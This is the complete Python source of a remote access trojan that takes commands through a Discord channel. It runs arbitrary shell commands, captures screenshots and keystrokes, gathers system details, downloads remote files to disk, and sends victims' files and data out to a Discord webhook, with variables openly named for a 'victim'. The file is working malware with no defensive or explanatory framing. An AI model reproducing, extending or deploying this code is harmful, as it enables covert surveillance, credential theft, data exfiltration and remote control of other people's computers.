import os
import sys
import time
import platform
import subprocess
import threading
import requests
from io import BytesIO
from dotenv import load_dotenv
import mss
from PIL import Image
import psutil
from pynput import keyboard

load_dotenv()

WEBHOOK_URL = os.getenv("WEBHOOK_URL")
CHANNEL_ID = os.getenv("CHANNEL_ID")
BOT_TOKEN = os.getenv("BOT_TOKEN")
VICTIM_ID = os.getenv("VICTIM_ID", "victim-01")
POLL_INTERVAL = 5

API = f"https://discord.com/api/v10/channels/{CHANNEL_ID}/messages"
HEADERS = {"Authorization": f"Bot {BOT_TOKEN}"}

keylog_buffer = []
keylog_on = threading.Event()


def post(text=None, file=None, filename="output.txt", embed=None):
    data = {"content": text, "username": VICTIM_ID}
    embeds = [{"title": embed}] if embed else []
    files = {"files[0]": (filename, file)} if file else None
    try:
        requests.post(
            WEBHOOK_URL,
            data=data,
            files=files,
            json={"embeds": embeds} if embeds else None,
            timeout=15,
        )
    except Exception as e:
        print(f"[!] post failed: {e}")


def heartbeat_loop():
    while True:
        post(embed=f"HEARTBEAT|{VICTIM_ID}")
        time.sleep(60)


def get_last_command():
    try:
        r = requests.get(f"{API}?limit=10", headers=HEADERS, timeout=10)
        msgs = r.json()
        for m in msgs:  # newest first
            c = m.get("content", "")
            if c.startswith(f"!cmd {VICTIM_ID} "):
                return c, m["id"]
    except Exception:
        pass
    return None, None


def run_shell(cmd):
    try:
        out = subprocess.run(
            cmd, shell=True, capture_output=True, text=True, timeout=60
        )
        result = out.stdout + out.stderr or "(no output)"
    except Exception as e:
        result = f"error: {e}"
    post(f"**shell** `{cmd}`:\n```\n{result[:1900]}\n```")


def do_screenshot():
    with mss.mss() as sct:
        img = Image.frombytes(
            "RGB", sct.size, sct.grab(sct.monitors[0]).bgra, "raw", "BGRX"
        )
        buf = BytesIO()
        img.save(buf, "PNG")
        post("**screenshot**:", file=buf.getvalue(), filename="screenshot.png")


def do_sysinfo():
    info = {
        "host": platform.node(),
        "os": platform.platform(),
        "user": os.getenv("USERNAME") or os.getenv("USER"),
        "python": platform.python_version(),
        "cpu": platform.processor(),
        "ram": f"{psutil.virtual_memory().total / 1e9:.1f} GB",
        "disks": {
            d.mountpoint: f"{psutil.disk_usage(d.mountpoint).free/1e9:.0f}GB free"
            for d in psutil.disk_partitions()[:3]
        },
        "ips": [
            a
            for a in [ni.address for ni in [x for x in psutil.net_if_addrs().values()]]
        ][:4],
    }
    post(f"**sysinfo**:\n```\n{info}\n```")


def do_download(path):
    try:
        with open(path, "rb") as f:
            post(
                f"**download** `{path}`:",
                file=f.read(),
                filename=os.path.basename(path),
            )
    except Exception as e:
        post(f"**download** failed: `{e}`")


def do_upload(url, path):
    try:
        r = requests.get(url, timeout=60)
        with open(path, "wb") as f:
            f.write(r.content)
        post(f"**upload** saved `{path}` ({len(r.content)} bytes)")
    except Exception as e:
        post(f"**upload** failed: `{e}`")


def on_key(key):
    if keylog_on.is_set():
        try:
            keylog_buffer.append(key.char)
        except AttributeError:
            keylog_buffer.append(f"[{key.name}]")


def handle_keylog(action):
    global keylog_buffer
    if action == "start":
        keylog_buffer = []
        keylog_on.set()
        post("**keylog** started")
    elif action == "stop":
        keylog_on.clear()
        post("**keylog** stopped")
    elif action == "dump":
        data = "".join(keylog_buffer)
        post("**keylog dump**:", file=data.encode(), filename="keys.txt")


def main():
    post(f"🐛 **{VICTIM_ID} online**")
    threading.Thread(target=heartbeat_loop, daemon=True).start()
    threading.Thread(
        target=keyboard.Listener(on_press=on_key).start, daemon=True
    ).start()

    handled = set()
    while True:
        cmd, msg_id = get_last_command()
        if cmd and msg_id not in handled:
            handled.add(msg_id)
            parts = cmd[len(f"!cmd {VICTIM_ID} ") :].split()
            op = parts[0]

            if op == "shell":
                run_shell(" ".join(parts[1:]))
            elif op == "screenshot":
                do_screenshot()
            elif op == "sysinfo":
                do_sysinfo()
            elif op == "download":
                do_download(" ".join(parts[1:]))
            elif op == "upload":
                do_upload(parts[1], " ".join(parts[2:]))
            elif op == "keylog":
                handle_keylog(parts[1])
        time.sleep(POLL_INTERVAL)


if __name__ == "__main__":
    main()
